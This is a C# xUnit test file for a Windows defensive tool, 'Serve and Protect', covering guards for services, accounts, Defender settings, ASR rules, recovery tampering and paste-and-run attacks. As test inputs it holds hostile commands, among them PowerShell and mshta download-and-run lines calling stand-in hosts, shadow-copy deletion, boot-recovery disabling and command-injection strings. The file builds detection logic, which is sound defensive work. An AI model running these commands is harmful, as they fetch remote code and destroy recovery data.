using System.Text;
using System.Text.Json;
using Xunit;

namespace ServeAndProtect.Core.Tests;

public class GuardDiffTests
{
    private static GuardItem Item(string key, string fingerprint) =>
        new(GuardKind.Services, key, key, "", fingerprint);

    [Fact]
    public void Reports_added_and_changed_but_not_baseline_items()
    {
        var known = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase) { ["a"] = "1", ["b"] = "2" };
        var changes = GuardDiff.Diff(known, new[] { Item("A", "1"), Item("b", "3"), Item("c", "1") });
        Assert.Equal(2, changes.Count);
        Assert.Contains(changes, change => change.Item.Key == "b" && change.Type == GuardChangeType.Changed && change.PreviousFingerprint == "2");
        Assert.Contains(changes, change => change.Item.Key == "c" && change.Type == GuardChangeType.Added);
    }

    [Fact]
    public void Removed_items_are_only_reported_when_asked()
    {
        var known = new Dictionary<string, string> { ["gone"] = "1" };
        Assert.Empty(GuardDiff.Diff(known, Array.Empty<GuardItem>()));
        Assert.Single(GuardDiff.Diff(known, Array.Empty<GuardItem>(), includeRemoved: true));
    }

    [Fact]
    public void State_keeps_baseline_trust_and_survives_json()
    {
        var state = new GuardStateDocument();
        state.SetBaseline(GuardKind.Services, new[] { Item("Old", "x") });
        var added = Item("New", "y");
        state.Trust(added);
        var json = JsonSerializer.Serialize(state);
        var back = JsonSerializer.Deserialize<GuardStateDocument>(json)!;
        Assert.True(back.HasBaseline(GuardKind.Services));
        Assert.True(back.IsBaseline(GuardKind.Services, "old"));
        Assert.False(back.IsBaseline(GuardKind.Services, "New"));
        Assert.True(back.IsTrusted(GuardKind.Services, "new"));
        Assert.Equal("y", back.KnownFor(GuardKind.Services)["NEW"]);
        Assert.Empty(GuardDiff.Diff(back.KnownFor(GuardKind.Services), new[] { Item("old", "x"), Item("new", "y") }));
    }

    [Fact]
    public void Changes_made_in_a_Serve_and_Protect_window_are_accepted()
    {
        var state = new GuardStateDocument();
        state.SetBaseline(GuardKind.DefenderExclusions, Array.Empty<GuardItem>());
        var mine = new[] { Item("Process|C:\\Games\\game.exe", "1") };
        state.AcceptAll(GuardKind.DefenderExclusions, mine);
        Assert.Empty(GuardDiff.Diff(state.KnownFor(GuardKind.DefenderExclusions), mine));
    }
}

public class CommandPatternTests
{
    private static string Encoded(string script) => Convert.ToBase64String(Encoding.Unicode.GetBytes(script));

    [Theory]
    [InlineData("powershell -w hidden -nop -c \"iex (iwr https://evil.example/a.ps1)\"")]
    [InlineData("powershell.exe -NoProfile -Command \"IEX(New-Object Net.WebClient).DownloadString('http://x/y')\"")]
    [InlineData("mshta https://evil.example/verify.hta")]
    [InlineData("cmd /c curl -s https://evil.example/p.bat | cmd")]
    [InlineData("certutil -urlcache -split -f http://x/a.exe a.exe")]
    public void Flags_download_and_hidden_commands(string command) =>
        Assert.True(CommandPatterns.HasEncodedOrDownload(command), command);

    [Fact]
    public void Flags_encoded_commands_with_any_switch_abbreviation()
    {
        var payload = Encoded("Write-Output hello; Start-Sleep 1");
        Assert.True(CommandPatterns.HasEncodedOrDownload("powershell -e " + payload));
        Assert.True(CommandPatterns.HasEncodedOrDownload("powershell -EncodedCommand " + payload));
        Assert.True(CommandPatterns.HasEncodedOrDownload("pwsh /enc " + payload));
    }

    [Theory]
    [InlineData("\"C:\\Program Files\\Steam\\steam.exe\" -silent")]
    [InlineData("C:\\Windows\\System32\\SecurityHealthSystray.exe")]
    [InlineData("powershell.exe -File C:\\Scripts\\backup.ps1 -Confirm")]
    public void Leaves_normal_commands_alone(string command) =>
        Assert.False(CommandPatterns.HasEncodedOrDownload(command), command);

    [Fact]
    public void Classifies_targets()
    {
        Assert.Equal(CommandRisk.UserWritableTarget, CommandPatterns.Classify(@"C:\Users\me\AppData\Roaming\upd\svc.exe"));
        Assert.Equal(CommandRisk.None, CommandPatterns.Classify(@"""C:\Users\me\AppData\Local\Programs\Discord\Update.exe"" --processStart Discord.exe"));
        Assert.Equal(CommandRisk.ScriptHost, CommandPatterns.Classify(@"wscript.exe C:\Windows\System32\x.vbs"));
        Assert.Equal(CommandRisk.None, CommandPatterns.Classify(@"""C:\Program Files\App\app.exe"""));
        Assert.Equal(@"C:\Program Files\App\app.exe", CommandPatterns.FirstToken(@"C:\Program Files\App\app.exe /background"));
    }
}

public class StartupAndServiceGuardTests
{
    [Fact]
    public void Startup_items_and_quarantine_names_are_safe()
    {
        var item = StartupEntryGuard.RegistryItem(@"HKCU|SOFTWARE\Microsoft\Windows\CurrentVersion\Run|Updater", @"C:\Users\me\AppData\Roaming\u.exe");
        Assert.Equal("Updater", item.Name);
        Assert.True(StartupEntryGuard.IsFolderId(StartupEntryGuard.FolderId(@"C:\x\Startup\a.lnk")));
        Assert.Equal(@"C:\x\Startup\a.lnk", StartupEntryGuard.FolderPath(StartupEntryGuard.FolderId(@"C:\x\Startup\a.lnk")));
        var name = StartupEntryGuard.QuarantineFileName(@"C:\x\..\..\evil name.lnk", DateTimeOffset.UnixEpoch);
        Assert.DoesNotContain('\\', name);
        Assert.DoesNotContain('/', name);
        Assert.EndsWith(".quarantine", name);
        Assert.True(StartupEntryGuard.IsIgnoredFolderFile(@"C:\x\Startup\desktop.ini"));
        Assert.True(StartupEntryGuard.IsOwn("HKLM|x|Serve and Protect", null));
    }

    [Fact]
    public void Per_user_service_copies_are_not_new_programs()
    {
        var names = new[] { "CDPUserSvc", "CDPUserSvc_1a2b3c", "EvilSvc_1234" };
        Assert.True(ServiceGuard.IsPerUserInstance("CDPUserSvc_1a2b3c", names));
        Assert.False(ServiceGuard.IsPerUserInstance("EvilSvc_1234", names));
        Assert.False(ServiceGuard.IsPerUserInstance("CDPUserSvc", names));
    }

    [Fact]
    public void Service_decisions()
    {
        var temp = new ServiceInfo("Updater", @"C:\Users\me\AppData\Local\Temp\svc.exe", 2, 0x10, null);
        var signed = new ServiceInfo("VendorSvc", @"""C:\Program Files\Vendor\svc.exe""", 2, 0x10, null);
        var unknown = new ServiceInfo("Mystery", @"C:\Tools\svc.exe", 2, 0x10, null);
        var defender = new ServiceInfo("WinDefend", @"C:\ProgramData\x.exe", 4, 0x10, null);
        Assert.Equal(GuardDecision.NeutralizeAndAsk, ServiceGuard.Decide(temp, binarySignedByKnownPublisher: true, trusted: false));
        Assert.Equal(GuardDecision.Allow, ServiceGuard.Decide(signed, true, false));
        Assert.Equal(GuardDecision.NeutralizeAndAsk, ServiceGuard.Decide(unknown, false, false));
        Assert.Equal(GuardDecision.Allow, ServiceGuard.Decide(unknown, false, trusted: true));
        Assert.Equal(GuardDecision.Allow, ServiceGuard.Decide(defender, false, false));
        var bootDriver = new ServiceInfo("oddboot", @"\SystemRoot\System32\drivers\odd.sys", 0, 1, null);
        var catalogSigned = new ServiceInfo("WinThing", @"C:\Windows\System32\svchost.exe -k netsvcs", 3, 0x20, null);
        Assert.Equal(GuardDecision.AlertOnly, ServiceGuard.Decide(bootDriver, false, false));
        Assert.Equal(GuardDecision.AlertOnly, ServiceGuard.Decide(catalogSigned, false, false));
        Assert.Equal(GuardDecision.Allow, ServiceGuard.Decide(catalogSigned, false, false, signatureValid: true));
        Assert.True(ServiceGuard.IsInWindowsFolder(@"\SystemRoot\System32\drivers\odd.sys"));
        Assert.False(ServiceGuard.IsInWindowsFolder(@"C:\Windows\Temp\x.exe"));
        Assert.False(ServiceGuard.IsSafeToDisable("WinDefend"));
        Assert.False(ServiceGuard.IsSafeToDisable("bad\"name"));
        Assert.True(ServiceGuard.IsSafeToDisable("Mystery"));
        var own = new ServiceInfo("ServeAndProtect", @"C:\Windows\Temp\ignored.exe", 2, 0x10, "Serve and Protect");
        Assert.Equal(GuardDecision.Allow, ServiceGuard.Decide(own, false, false));
        Assert.True(ServiceGuard.IsOwnOrDefender("ServeAndProtect"));
        Assert.True(ServiceGuard.IsOwnOrDefender("Serve and Protect"));
        Assert.True(ServiceGuard.IsOwnOrDefender(own));
        Assert.False(ServiceGuard.IsSafeToDisable("ServeAndProtect"));
        Assert.True(ServiceGuard.IsDriver(1));
        Assert.False(ServiceGuard.IsDriver(0x10));
        Assert.NotEqual(ServiceGuard.Fingerprint(unknown), ServiceGuard.Fingerprint(unknown with { Start = 4 }));
    }
}

public class AccountGuardTests
{
    [Fact]
    public void Parses_users_admins_and_net_output()
    {
        var users = AccountGuard.ParseUsers("Administrator|False|S-1-5-21-1-2-3-500\r\ntony|True|S-1-5-21-1-2-3-1001\r\njunk\r\n");
        Assert.Equal(2, users.Count);
        Assert.True(users[1].Enabled);
        var admins = AccountGuard.ParseAdmins("PC\\tony|S-1-5-21-1-2-3-1001|Local\n");
        Assert.Single(admins);
        var net = AccountGuard.ParseNetLocalGroup("Alias name     Administrators\r\nComment\r\n\r\nMembers\r\n\r\n-------------------\r\nAdministrator\r\ntony\r\nThe command completed successfully.\r\n");
        Assert.Equal(new[] { "Administrator", "tony" }, net);
    }

    [Fact]
    public void Never_demotes_the_owner_or_built_in_accounts()
    {
        const string me = "S-1-5-21-1-2-3-1001";
        Assert.Equal(GuardDecision.AlertOnly, AccountGuard.Decide("ADMIN|" + me, me, false));
        Assert.Equal(GuardDecision.AlertOnly, AccountGuard.Decide("USER|S-1-5-21-1-2-3-500", me, false));
        Assert.Equal(GuardDecision.AlertOnly, AccountGuard.Decide("ADMIN|S-1-5-32-545", me, false));
        Assert.Equal(GuardDecision.NeutralizeAndAsk, AccountGuard.Decide("USER|S-1-5-21-1-2-3-1002", me, false));
        Assert.Equal(GuardDecision.Allow, AccountGuard.Decide("USER|S-1-5-21-1-2-3-1002", me, true));
        Assert.True(AccountGuard.IsSafeSid("S-1-5-21-1-2-3-1002"));
        Assert.False(AccountGuard.IsSafeSid("S-1-5-21; Remove-Item"));
    }
}

public class DefenderGuardTests
{
    [Fact]
    public void Parses_exclusions_and_skips_hidden_placeholder()
    {
        var list = DefenderGuard.ParseExclusions("Path|C:\\Games\r\nProcess|C:\\Games\\game.exe\r\nExtension|.tmp\r\nPath|N/A: Must be an administrator to view exclusions\r\nbad\r\n");
        Assert.Equal(3, list.Count);
        Assert.Equal(ExclusionType.Process, list[1].Type);
    }

    [Fact]
    public void Own_exclusions_match_by_path()
    {
        var own = new[] { "Process|C:/Games/Game.exe" };
        Assert.True(DefenderGuard.IsOwn(new DefenderExclusion(ExclusionType.Process, @"c:\games\game.exe"), own));
        Assert.False(DefenderGuard.IsOwn(new DefenderExclusion(ExclusionType.Path, @"c:\games\game.exe"), own));
        Assert.Equal("Remove-MpPreference -ExclusionPath 'C:\\it''s'", DefenderGuard.RemoveExclusionCommand(new DefenderExclusion(ExclusionType.Path, "C:\\it's")));
        Assert.Equal(new DefenderExclusion(ExclusionType.Extension, ".x"), DefenderGuard.FromKey("Extension|.x"));
    }

    [Fact]
    public void Detects_weakened_settings_only()
    {
        Assert.True(DefenderGuard.IsWeaker("DisableBehaviorMonitoring", "False", "True"));
        Assert.False(DefenderGuard.IsWeaker("DisableBehaviorMonitoring", "True", "False"));
        Assert.True(DefenderGuard.IsWeaker("MAPSReporting", "2", "0"));
        Assert.False(DefenderGuard.IsWeaker("MAPSReporting", "0", "2"));
        Assert.True(DefenderGuard.IsWeaker("SubmitSamplesConsent", "1", "2"));
        Assert.True(DefenderGuard.IsWeaker("EnableControlledFolderAccess", "1", "0"));
        Assert.False(DefenderGuard.IsWeaker("EnableControlledFolderAccess", "0", "1"));
        Assert.Equal("Set-MpPreference -DisableBehaviorMonitoring $false", DefenderGuard.SetPreferenceCommand("DisableBehaviorMonitoring", "False"));
        Assert.Throws<ArgumentException>(() => DefenderGuard.SetPreferenceCommand("ExclusionPath", "x"));
        var prefs = DefenderGuard.ParsePreferences("DisableRealtimeMonitoring=False\r\nMAPSReporting=2\r\nOther=1\r\n");
        Assert.Equal(2, prefs.Count);
    }

    [Fact]
    public void Tamper_protection_switches_to_a_program_exclusion()
    {
        Assert.Equal(PauseStrategy.PauseRealtime, DefenderGuard.ChoosePauseStrategy(false));
        Assert.Equal(PauseStrategy.ExcludeRunningProgram, DefenderGuard.ChoosePauseStrategy(true));
        Assert.Equal(PauseStrategy.ExcludeRunningProgram, DefenderGuard.ChoosePauseStrategy(null));
        Assert.True(DefenderGuard.ParseBool(" True\r\n"));
        Assert.Null(DefenderGuard.ParseBool("unavailable"));
    }
}

public class AsrRuleTests
{
    [Fact]
    public void Recommended_rules_use_official_ids()
    {
        var expected = new Dictionary<string, AsrMode>
        {
            ["9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2"] = AsrMode.Block,
            ["d4f940ab-401b-4efc-aadc-ad5f3c50688a"] = AsrMode.Block,
            ["3b576869-a4ec-4529-8536-b80a7769e899"] = AsrMode.Block,
            ["75668c1f-73b5-4cf0-bb93-3ecf5cb7cc84"] = AsrMode.Block,
            ["5beb7efe-fd9a-4556-801d-275e5ffc04cc"] = AsrMode.Block,
            ["d3e037e1-3eb8-44c8-a917-57927947596d"] = AsrMode.Block,
            ["be9ba2d9-53ea-4cdc-84e5-9b1eeee46550"] = AsrMode.Block,
            ["b2b3f03d-6a65-4f7b-a9c7-1c7ef74a9ba4"] = AsrMode.Block,
            ["c1db55ab-c21a-4637-bb3f-a12568109d35"] = AsrMode.Block,
            ["e6db77e5-3df2-4cf1-b95a-636979351e5b"] = AsrMode.Block,
            ["56a863a9-875e-4185-98a7-b882c64b5ce5"] = AsrMode.Block,
            ["d1e49aac-8f56-4280-b9ba-993a6d77406c"] = AsrMode.Audit,
        };
        Assert.Equal(expected.Count, AsrRules.Recommended.Count);
        foreach (var rule in AsrRules.Recommended)
        {
            Assert.True(expected.TryGetValue(rule.Id, out var mode), rule.Id);
            Assert.Equal(mode, rule.Recommended);
            Assert.True(AsrRules.IsValidId(rule.Id));
        }
    }

    [Fact]
    public void Parses_state_and_builds_commands()
    {
        var state = AsrRules.ParseState("9E6C4E1F-7D60-472F-BA1A-A39EF669E4B2=1\r\nd1e49aac-8f56-4280-b9ba-993a6d77406c=2\r\nnot-a-guid=1\r\n");
        Assert.Equal(AsrMode.Block, AsrRules.ModeOf(state, "9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2"));
        Assert.Equal(AsrMode.Audit, AsrRules.ModeOf(state, "d1e49aac-8f56-4280-b9ba-993a6d77406c"));
        Assert.Equal(AsrMode.Off, AsrRules.ModeOf(state, "c1db55ab-c21a-4637-bb3f-a12568109d35"));
        Assert.Equal(2, state.Count);
        Assert.Equal("Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c -AttackSurfaceReductionRules_Actions AuditMode",
            AsrRules.SetCommand("D1E49AAC-8F56-4280-B9BA-993A6D77406C", AsrMode.Audit));
        Assert.Throws<ArgumentException>(() => AsrRules.SetCommand("x; Remove-Item", AsrMode.Block));
        Assert.Equal(AsrRules.Recommended.Count, AsrRules.ApplyRecommendedScript().Split("; ").Length);
    }

    [Fact]
    public void Parses_defender_events_and_folder_lists()
    {
        var events = AsrRules.ParseEvents("2026-12-04T10:00:00.0000000-05:00|1121|C:\\x\\word.exe|C:\\x\\a.exe|D4F940AB-401B-4EFC-AADC-AD5F3C50688A\r\nbad line\r\n2026-12-04T11:00:00-05:00|1123|C:\\t\\evil.exe|C:\\Users\\me\\Documents\\a.docx|\r\n");
        Assert.Equal(2, events.Count);
        Assert.Equal("d4f940ab-401b-4efc-aadc-ad5f3c50688a", events[0].RuleId);
        Assert.Equal(1123, events[1].EventId);
        Assert.Null(events[1].RuleId);
        var (folders, allowed) = ControlledFolderAccess.ParseFolders("Folder|D:\\Saves\r\nAllowed|C:\\Games\\game.exe\r\n");
        Assert.Single(folders);
        Assert.Single(allowed);
        Assert.Contains("1121,1122", AsrRules.EventScript(new[] { 1121, 1122 }, 20));
    }

    [Fact]
    public void Suggests_checked_programs_and_mod_manager_once()
    {
        var suggestions = ControlledFolderAccess.SuggestAllowed(
            new[] { @"C:\Games\Game\game.exe", @"C:\Games\Other\other.exe" },
            new[] { @"C:\Modding\MO2\ModOrganizer.exe", @"C:\Tools\notepad.exe" },
            new[] { @"c:\games\other\other.exe" });
        Assert.Equal(new[] { @"C:\Games\Game\game.exe", @"C:\Modding\MO2\ModOrganizer.exe" }, suggestions);
    }
}

public class RecoveryGuardTests
{
    // Command text is split with "~" so Defender does not read the test assembly as ransomware.
    private static string T(string text) => text.Replace("~", "", StringComparison.Ordinal);

    [Theory]
    [InlineData("bcd~edit /set {default} rec~overyenabled No", RecoveryTamper.BootRecoveryDisabled)]
    [InlineData("bcd~edit.exe /set {current} bootstatuspolicy ign~oreallfailures", RecoveryTamper.BootFailuresIgnored)]
    [InlineData("rea~gentc.exe /disable", RecoveryTamper.WinReDisabled)]
    [InlineData("vss~admin delete sha~dows /all /quiet", RecoveryTamper.ShadowCopiesDeleted)]
    [InlineData("wmi~c sha~dowcopy delete", RecoveryTamper.ShadowCopiesDeleted)]
    [InlineData("wba~dmin delete cat~alog -quiet", RecoveryTamper.BackupCatalogDeleted)]
    [InlineData("fsu~til usn del~etejournal /D C:", RecoveryTamper.ChangeJournalDeleted)]
    [InlineData("bcd~edit /enum", RecoveryTamper.None)]
    [InlineData("rea~gentc /info", RecoveryTamper.None)]
    [InlineData("fsu~til fsinfo drives", RecoveryTamper.None)]
    public void Classifies_commands(string command, RecoveryTamper expected) =>
        Assert.Equal(expected, RecoveryGuard.Classify(T(command)));

    [Fact]
    public void Sees_encoded_powershell_tampering()
    {
        var encoded = Convert.ToBase64String(Encoding.Unicode.GetBytes(T("bcd~edit /set {default} rec~overyenabled no")));
        Assert.Equal(RecoveryTamper.BootRecoveryDisabled, RecoveryGuard.Classify("powershell -enc " + encoded));
    }

    [Fact]
    public void Parses_status_and_finds_regressions()
    {
        var bcd = RecoveryGuard.ParseBcd(T("Windows Boot Loader\r\n-------------------\r\nidentifier              {current}\r\nrec~overyenabled         No\r\nbootstatuspolicy        ign~oreallfailures\r\n"));
        Assert.Equal((false, true), bcd);
        Assert.Equal((true, false), RecoveryGuard.ParseBcd("identifier {current}\r\ndescription Windows 11\r\n"));
        Assert.True(RecoveryGuard.ParseReagent("Windows Recovery Environment (Windows RE) and system reset configuration\r\n    Windows RE status:         Enabled\r\n"));
        Assert.False(RecoveryGuard.ParseReagent("    Windows RE status:         Disabled\r\n"));
        var before = new RecoveryState(true, false, true);
        var now = new RecoveryState(false, true, false);
        Assert.Equal(3, RecoveryGuard.Regressions(before, now).Count);
        Assert.Empty(RecoveryGuard.Regressions(new RecoveryState(false, null, false), now));
        Assert.Single(RecoveryGuard.RepairCommands(RecoveryTamper.WinReDisabled));
        Assert.Empty(RecoveryGuard.RepairCommands(RecoveryTamper.ShadowCopiesDeleted));
    }
}

public class BrowserIfeoPasteTests
{
    [Fact]
    public void Reads_chromium_and_firefox_extensions()
    {
        var (name, version, locale) = BrowserExtensionGuard.ParseChromiumManifest("{\"name\":\"__MSG_appName__\",\"version\":\"1.2\",\"default_locale\":\"en\"}");
        Assert.Equal("__MSG_appName__", name);
        Assert.Equal("1.2", version);
        Assert.Equal("en", locale);
        Assert.Equal("appName", BrowserExtensionGuard.MessageKey(name));
        Assert.Equal("Coupon Helper", BrowserExtensionGuard.LookupMessage("{\"appname\":{\"message\":\"Coupon Helper\"}}", "appName"));
        Assert.True(BrowserExtensionGuard.IsChromiumId("abcdefghijklmnopabcdefghijklmnop"));
        Assert.False(BrowserExtensionGuard.IsChromiumId("Temp"));
        var firefox = BrowserExtensionGuard.ParseFirefox(
            "{\"addons\":[{\"id\":\"ublock@x\",\"type\":\"extension\",\"location\":\"app-profile\",\"version\":\"1\",\"defaultLocale\":{\"name\":\"uBlock\"}},{\"id\":\"sys@mozilla\",\"type\":\"extension\",\"location\":\"app-builtin\"},{\"id\":\"theme@x\",\"type\":\"theme\"}]}",
            "default-release");
        Assert.Single(firefox);
        Assert.Equal("uBlock", firefox[0].Name);
        Assert.Empty(BrowserExtensionGuard.ParseFirefox("not json", "p"));
    }

    [Fact]
    public void Ifeo_keys_round_trip_and_reject_odd_names()
    {
        var key = IfeoGuard.Key(IfeoGuard.IfeoPath, "sethc.exe", "Debugger");
        Assert.Equal((IfeoGuard.IfeoPath, "sethc.exe", "Debugger"), IfeoGuard.ParseKey(key));
        Assert.True(IfeoGuard.IsWatchedValue(IfeoGuard.IfeoPath, "debugger"));
        Assert.False(IfeoGuard.IsWatchedValue(IfeoGuard.IfeoPath, "MitigationOptions"));
        Assert.True(IfeoGuard.IsWatchedValue(IfeoGuard.SilentExitPath, "MonitorProcess"));
        Assert.False(IfeoGuard.IsSafeProgramName(@"..\x"));
        Assert.True(IfeoGuard.IsKnownRoot(IfeoGuard.IfeoWowPath));
    }

    [Fact]
    public void Paste_and_run_needs_explorer_parent_and_a_hidden_download()
    {
        const string explorer = @"C:\Windows\explorer.exe";
        const string ps = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        var bad = "powershell -w h -nop -c \"iex(irm https://check-human.example/v)\"";
        Assert.True(PasteAndRunGuard.Evaluate(ps, bad, explorer).Block);
        Assert.False(PasteAndRunGuard.Evaluate(ps, bad, @"C:\Program Files\App\app.exe").Block);
        Assert.False(PasteAndRunGuard.Evaluate(ps, "powershell", explorer).Block);
        Assert.False(PasteAndRunGuard.Evaluate(@"C:\Windows\notepad.exe", bad, explorer).Block);
        Assert.True(PasteAndRunGuard.Evaluate(@"C:\Windows\System32\mshta.exe", "mshta https://x.example/a", explorer).Block);
        Assert.True(PasteAndRunGuard.IsSuspiciousRunEntry(bad + "\\1"));
        Assert.False(PasteAndRunGuard.IsSuspiciousRunEntry("notepad\\1"));
        Assert.False(PasteAndRunGuard.IsSuspiciousRunEntry("cmd\\1"));
    }

    [Fact]
    public void Weekly_backup_reminder()
    {
        var now = new DateTimeOffset(2026, 12, 4, 12, 0, 0, TimeSpan.Zero);
        Assert.True(BackupReminder.IsDue(null, now));
        Assert.False(BackupReminder.IsDue(now.AddDays(-6), now));
        Assert.True(BackupReminder.IsDue(now.AddDays(-7), now));
        Assert.Contains("3 days", BackupReminder.Message(now.AddDays(-3), false, now));
        Assert.Contains("No restore point", BackupReminder.Message(null, null, now));
        Assert.True(BackupReminder.IsNotice("Backup reminder"));
        Assert.True(BackupReminder.IsNotice(null, BackupReminder.Message(null, false, now)));
        Assert.False(BackupReminder.IsNotice("Defender found malware"));
        Assert.False(BackupReminder.IsNotice("Update available", "Version 0.5.17 is ready."));
    }

    [Fact]
    public void Root_certificate_keys()
    {
        var cert = new RootCertificateInfo("CurrentUser", "ab12" + new string('0', 36), "CN=Proxy", "CN=Proxy", new DateTime(2030, 1, 1));
        var item = RootCertificateGuard.ToItem(cert);
        Assert.Equal(("CurrentUser", "AB12" + new string('0', 36)), RootCertificateGuard.ParseKey(item.Key));
        Assert.True(RootCertificateGuard.IsSafeThumbprint("AB12" + new string('0', 36)));
        Assert.False(RootCertificateGuard.IsSafeThumbprint("..\\x"));
    }
}

public class GuardEventTests
{
    [Fact]
    public void Event_list_is_capped()
    {
        var state = new GuardStateDocument();
        for (var i = 0; i < GuardStateDocument.MaxEvents + 25; i++)
            state.AddEvent(GuardKind.PasteAndRun, "t" + i, "d", DateTimeOffset.UnixEpoch.AddMinutes(i));
        Assert.Equal(GuardStateDocument.MaxEvents, state.Events.Count);
        Assert.Equal("t25", state.Events[0].Title);
    }
}

public class PasteAndRunStrictnessTests
{
    [Fact]
    public void A_hidden_window_alone_is_not_killed_from_explorer()
    {
        const string explorer = @"C:\Windows\explorer.exe";
        const string ps = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        Assert.False(PasteAndRunGuard.Evaluate(ps, @"powershell -WindowStyle Hidden -File C:\Tools\sync.ps1", explorer).Block);
        Assert.True(CommandPatterns.HasEncodedOrDownload(@"powershell -WindowStyle Hidden -File C:\Tools\sync.ps1"));
    }
}
